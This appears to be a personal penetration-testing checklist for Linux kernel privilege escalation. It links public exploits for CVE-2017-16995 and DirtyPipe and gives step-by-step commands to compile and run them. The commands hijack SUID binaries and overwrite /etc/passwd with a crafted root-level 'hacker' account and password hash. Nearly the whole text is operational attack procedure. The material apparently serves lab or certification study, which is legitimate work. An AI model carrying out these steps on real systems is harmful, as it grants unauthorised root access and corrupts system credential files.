- Linux Kernel < 4.13.9
	- [ ] https://www.exploit-db.com/exploits/45010
	- [ ] `which gcc`
	- [ ] `gcc cve-2017-16995.c -o cve-2017-16995`
	- [ ] `./cve-2017-16995`
- Linux Kernel 5.8 < 5.16.11 - Local Privilege Escalation (LPE) (DirtyPipe)
	- [ ] https://www.exploit-db.com/exploits/50808
	- [ ] https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits
	- [ ] https://github.com/febinrev/dirtypipez-exploit
	- [ ] `which gcc`
	1. Method - 1
		- [ ] `gcc dirtypipe.c -o dirtypipe`
		- [ ] `find / -perm -4000 2>/dev/null`
		- [ ] `./dirtypipe /usr/bin/su`
		- [ ] `./exploit-2 /usr/bin/sudo`
	2.  Method - 2
		- [ ] `openssl passwd -6 --salt test "password"`
		- [ ] `<dòng_user_root_mới>`
		- [ ] `hacker:$6$test$zW0OdEUeeqYAEUmnXZ3CcdTnF867qiC1306IvgaUfV7MqmQ0lBIaxFBkpxpaEqO5eLJrDe2F8PaZXYM0eTP04.:0:0::/root:/bin/bash`
		- [ ] `grep -b <user> /etc/passwd`
			![[Screenshot 2026-11-27 at 20.13.13.png]]
			`<offset> = 189`
		- [ ] `cp /etc/passwd /tmp/passwd`
		- [ ] `./exploit /etc/passwd <offset> '<dòng_user_root_mới>'`